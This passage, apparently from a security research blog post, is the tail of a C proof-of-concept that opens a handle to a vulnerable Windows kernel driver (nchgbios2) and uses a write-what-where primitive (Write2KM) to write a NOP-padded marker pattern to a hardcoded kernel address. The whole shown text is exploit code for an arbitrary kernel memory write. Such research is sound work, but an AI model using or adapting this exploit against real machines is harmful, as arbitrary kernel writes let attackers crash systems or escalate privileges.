    printf("[+] NCHGService Kernel Probe!\n");
    printf("[>] 1. Getting handle to the vulnerable driver.\n");
    HANDLE nch = CreateFileW(L"\\\\.\\nchgbios2", GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);

    if (nch == INVALID_HANDLE_VALUE) {
        printf("[!] Unable to obtain a handle to the vulnerable driver, exiting...\n");
        exit(-1);
    }

    else {
        printf("[|]  - Got handle to driver!\n");
        DWORD64 Where = 0xffffb10023884000;
        char What[] = {

            0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90,
            0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90,
            0x0d, 0xf0, 0xad, 0xba, 0xef, 0xbe, 0xad, 0xde,
            0x0d, 0xf0, 0x0d, 0x90, 0xde, 0xc0, 0xaf, 0xde,
            0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90,
            0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90
        };
        SIZE_T Size = sizeof(What) / sizeof(What[0]);//0x8;
        printf("[|] Size of What data-to-write is %x\n", Size);
        Write2KM(nch, LPVOID(Where), What, Size);
    }
}
{{< /highlight >}}
{{< /tab >}}

{{< /tabs >}}

